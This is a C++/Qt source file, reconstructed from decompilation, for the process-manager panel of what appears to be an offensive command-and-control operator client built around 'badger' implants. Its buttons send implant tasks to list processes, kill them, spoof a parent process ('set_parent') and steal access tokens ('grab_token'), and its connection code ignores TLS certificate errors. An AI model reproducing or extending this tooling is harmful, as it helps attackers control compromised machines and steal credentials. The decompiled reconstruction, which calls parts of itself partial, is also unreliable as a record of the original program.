// ProcessManager - reconstructed from decompilation.
#include "ProcessManager.h"
#include "ui/ui_ProcessManager.h"
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonArray>
#include <QJsonValue>
#include <QTimer>
#include <QKeySequence>
#include <QHeaderView>
#include <QUrl>
#include <QMessageBox>
#include <QDockWidget>
#include <QMap>
#include <QMutex>
#include "MessageInfoWindow.h"
#include "RatelWorkerPListThread.h"

namespace {
QWebSocket *badgerWsOf(QObject *o) {
    return qobject_cast<QWebSocket *>(o->property("_badger_ws").value<QObject *>());
}
QWebSocket *apiWsOf(QObject *o) {
    return qobject_cast<QWebSocket *>(o->property("_ws").value<QObject *>());
}
void sendJson(QWebSocket *ws, const QJsonObject &obj) {
    if (ws)
        ws->sendTextMessage(QString::fromUtf8(QJsonDocument(obj).toJson(QJsonDocument::Compact)));
}
QString propString(QObject *o, const char *name, const char *fallback = nullptr) {
    const QString value = o->property(name).toString();
    if (!value.isEmpty() || !fallback)
        return value;
    return o->property(fallback).toString();
}
} // namespace

ProcessManager::ProcessManager(QWidget *parent) : QWidget(parent), ui(new Ui::ProcessManager) {
    ui->setupUi(this);
    ui->tableWidget_pstree->setContextMenuPolicy(Qt::CustomContextMenu);
    QHeaderView *header = ui->tableWidget_pstree->horizontalHeader();
    for (int col = 0; col < 5; ++col)
        header->setSectionResizeMode(col, QHeaderView::ResizeToContents);
    header->setStretchLastSection(true);
    setProperty("_update_count", 0);

    // recovered partial: original ctor received QWebSocket*, host/user/token/badger
    // strings, docks map and mutex as arguments.  The generated header exposes only
    // QWidget*; the members are carried through dynamic properties instead.
    const QString token = propString(this, "_token");
    if (!token.isEmpty()) {
        setProperty("_prefix", QString::fromUtf8("pstree ") + token.left(token.length() / 2));
    } else {
        setProperty("_prefix", QString::fromUtf8("pstree "));
    }

    QWebSocket *bws = new QWebSocket(QString(), QWebSocketProtocol::VersionLatest, this);
    setProperty("_badger_ws", QVariant::fromValue<QObject *>(bws));

    RatelWorkerPListThread *worker = new RatelWorkerPListThread();
    connect(worker, &RatelWorkerPListThread::worker_request, this, &ProcessManager::startPrimaryWorker);
    worker->start();
    setProperty("_worker", QVariant::fromValue<QObject *>(worker));

    ui->pushButton_close->setShortcut(QKeySequence(QString::fromUtf8("Ctrl+W")));

    QTimer *timer = new QTimer(this);
    connect(timer, &QTimer::timeout, this, &ProcessManager::updateInterval);
    timer->start(1000);
    setProperty("_timer", QVariant::fromValue<QObject *>(timer));

    connect(ui->pushButton_close, &QPushButton::clicked, this, &ProcessManager::on_pushButton_close_clicked);
    connect(ui->pushButton_refresh, &QPushButton::clicked, this, &ProcessManager::on_pushButton_refresh_clicked);
    connect(ui->pushButton_kill, &QPushButton::clicked, this, &ProcessManager::on_pushButton_kill_clicked);
    connect(ui->pushButton_spoof, &QPushButton::clicked, this, &ProcessManager::on_pushButton_spoof_clicked);
    connect(ui->pushButton_steal, &QPushButton::clicked, this, &ProcessManager::on_pushButton_steal_clicked);
    connect(ui->lineEdit, &QLineEdit::returnPressed, this, &ProcessManager::on_lineEdit_returnPressed);
}

ProcessManager::~ProcessManager() { delete ui; }

void ProcessManager::onConnected() {
    QWebSocket *bws = badgerWsOf(this);
    if (bws) {
        connect(bws, &QWebSocket::textMessageReceived, this, &ProcessManager::onTextMessageReceived,
                Qt::UniqueConnection);
    }
    QJsonObject creds;
    creds.insert(QString::fromUtf8("user"), propString(this, "_user"));
    creds.insert(QString::fromUtf8("token"), propString(this, "_token"));
    QJsonObject obj;
    obj.insert(QString::fromUtf8("creds"), creds);
    obj.insert(QString::fromUtf8("task"), 26);
    obj.insert(QString::fromUtf8("bgr"), propString(this, "_badger", "_bgr"));
    sendJson(bws, obj);
    on_pushButton_refresh_clicked();
}

void ProcessManager::onSslErrors(QList<QSslError> const&) {
    if (QWebSocket *bws = badgerWsOf(this))
        bws->ignoreSslErrors();
}

void ProcessManager::ws_badgerConn() {
    QString address = propString(this, "_url", "_address");
    const QStringList parts = address.split(QString::fromUtf8("//"));
    const QString host = parts.size() > 1 ? parts.at(1) : (parts.isEmpty() ? QString() : parts.at(0));
    const QUrl url(QString::fromUtf8("wss://") + host);
    QWebSocket *bws = badgerWsOf(this);
    if (!bws)
        return;
    connect(bws, &QWebSocket::connected, this, &ProcessManager::onConnected, Qt::UniqueConnection);
    connect(bws, QOverload<const QList<QSslError> &>::of(&QWebSocket::sslErrors),
            this, &ProcessManager::onSslErrors, Qt::UniqueConnection);
    bws->open(url);
}

void ProcessManager::updateInterval() {
    const int value = property("_update_count").toInt();
    ui->label_updated->setNum(value);
    setProperty("_update_count", value + 1);
}

void ProcessManager::startPrimaryWorker() { ws_badgerConn(); }

void ProcessManager::onTextMessageReceived(QString message) {
    const QStringList lines = message.split(QString::fromUtf8("\n"));
    if (lines.size() <= 1)
        return;
    QTableWidget *table = ui->tableWidget_pstree;
    table->blockSignals(true);
    table->setRowCount(0);
    int row = 0;
    for (const QString &line : lines) {
        if (line.isEmpty())
            continue;
        const QStringList parts = line.split(QString::fromUtf8("?"));
        if (parts.size() <= 5)
            continue;
        table->setRowCount(row + 1);
        for (int col = 0; col < 6; ++col) {
            QTableWidgetItem *item = new QTableWidgetItem(parts.at(col));
            item->setFlags(item->flags() & ~Qt::ItemIsEditable);
            table->setItem(row, col, item);
        }
        ++row;
    }
    table->blockSignals(false);
    setProperty("_update_count", 0);
}

void ProcessManager::on_lineEdit_returnPressed() {
    QTableWidget *table = ui->tableWidget_pstree;
    const QString filter = ui->lineEdit->text();
    const int rows = table->rowCount();
    if (filter.isEmpty()) {
        for (int row = 0; row < rows; ++row) {
            if (table->isRowHidden(row))
                table->showRow(row);
        }
        return;
    }
    for (int row = 0; row < rows; ++row) {
        bool match = false;
        for (int col = 0; col < 6 && !match; ++col) {
            if (QTableWidgetItem *item = table->item(row, col)) {
                if (item->text().contains(filter))
                    match = true;
            }
        }
        if (match) {
            if (table->isRowHidden(row))
                table->showRow(row);
        } else {
            table->hideRow(row);
        }
    }
}

void ProcessManager::on_pushButton_kill_clicked() {
    ui->tableWidget_pstree->blockSignals(true);
    const int row = ui->tableWidget_pstree->currentRow();
    if (row == -1) {
        ui->tableWidget_pstree->blockSignals(false);
        MessageInfoWindow *w = new MessageInfoWindow(QString::fromUtf8("No process selected"),
                                                     QString::fromUtf8("Error"), this);
        w->show();
        return;
    }
    QTableWidgetItem *pidItem = ui->tableWidget_pstree->item(row, 1);
    const QString cmd = QString::fromUtf8("kill ") + (pidItem ? pidItem->text() : QString());
    ui->tableWidget_pstree->blockSignals(false);
    QJsonObject bgrCmd;
    bgrCmd.insert(QString::fromUtf8("badger"), propString(this, "_badger", "_bgr"));
    bgrCmd.insert(QString::fromUtf8("cmd"), cmd);
    QJsonObject obj;
    obj.insert(QString::fromUtf8("task"), 17);
    obj.insert(QString::fromUtf8("bgr_cmd"), bgrCmd);
    sendJson(apiWsOf(this), obj);
    on_pushButton_refresh_clicked();
}

void ProcessManager::on_pushButton_close_clicked() {
    if (QWebSocket *bws = badgerWsOf(this))
        bws->abort();
    if (QTimer *timer = qobject_cast<QTimer *>(property("_timer").value<QObject *>())) {
        timer->stop();
        timer->deleteLater();
    }
    QMap<QString, QDockWidget *> *docks =
        static_cast<QMap<QString, QDockWidget *> *>(property("_docks").value<void *>());
    if (docks) {
        QDockWidget *dock = qobject_cast<QDockWidget *>(parentWidget());
        QMutex *mutex = static_cast<QMutex *>(property("_mutex").value<void *>());
        const QString title = windowTitle();
        if (mutex) mutex->lock();
        docks->remove(title);
        if (mutex) mutex->unlock();
        if (dock)
            dock->close();
    } else {
        close();
    }
}

void ProcessManager::on_pushButton_spoof_clicked() {
    ui->tableWidget_pstree->blockSignals(true);
    const int row = ui->tableWidget_pstree->currentRow();
    if (row == -1) {
        ui->tableWidget_pstree->blockSignals(false);
        MessageInfoWindow *w = new MessageInfoWindow(QString::fromUtf8("No process selected"),
                                                     QString::fromUtf8("Error"), this);
        w->show();
        return;
    }
    QTableWidgetItem *pidItem = ui->tableWidget_pstree->item(row, 1);
    const QString cmd = QString::fromUtf8("set_parent ") + (pidItem ? pidItem->text() : QString());
    ui->tableWidget_pstree->blockSignals(false);
    QJsonObject bgrCmd;
    bgrCmd.insert(QString::fromUtf8("badger"), propString(this, "_badger", "_bgr"));
    bgrCmd.insert(QString::fromUtf8("cmd"), cmd);
    QJsonObject obj;
    obj.insert(QString::fromUtf8("task"), 17);
    obj.insert(QString::fromUtf8("bgr_cmd"), bgrCmd);
    sendJson(apiWsOf(this), obj);
}

void ProcessManager::on_pushButton_steal_clicked() {
    ui->tableWidget_pstree->blockSignals(true);
    const int row = ui->tableWidget_pstree->currentRow();
    if (row == -1) {
        ui->tableWidget_pstree->blockSignals(false);
        MessageInfoWindow *w = new MessageInfoWindow(QString::fromUtf8("No process selected"),
                                                     QString::fromUtf8("Error"), this);
        w->show();
        return;
    }
    QTableWidgetItem *pidItem = ui->tableWidget_pstree->item(row, 1);
    const QString cmd = QString::fromUtf8("grab_token ") + (pidItem ? pidItem->text() : QString());
    ui->tableWidget_pstree->blockSignals(false);
    QJsonObject bgrCmd;
    bgrCmd.insert(QString::fromUtf8("badger"), propString(this, "_badger", "_bgr"));
    bgrCmd.insert(QString::fromUtf8("cmd"), cmd);
    QJsonObject obj;
    obj.insert(QString::fromUtf8("task"), 17);
    obj.insert(QString::fromUtf8("bgr_cmd"), bgrCmd);
    sendJson(apiWsOf(this), obj);
}

void ProcessManager::on_pushButton_refresh_clicked() {
    QString prefix = property("_prefix").toString();
    if (prefix.isEmpty() || prefix == QString::fromUtf8("pstree ")) {
        const QString token = propString(this, "_token");
        prefix = QString::fromUtf8("pstree ") + token.left(token.length() / 2);
    }
    QJsonObject bgrCmd;
    bgrCmd.insert(QString::fromUtf8("badger"), propString(this, "_badger", "_bgr"));
    bgrCmd.insert(QString::fromUtf8("cmd"), prefix);
    QJsonObject obj;
    obj.insert(QString::fromUtf8("task"), 17);
    obj.insert(QString::fromUtf8("bgr_cmd"), bgrCmd);
    sendJson(apiWsOf(this), obj);
}
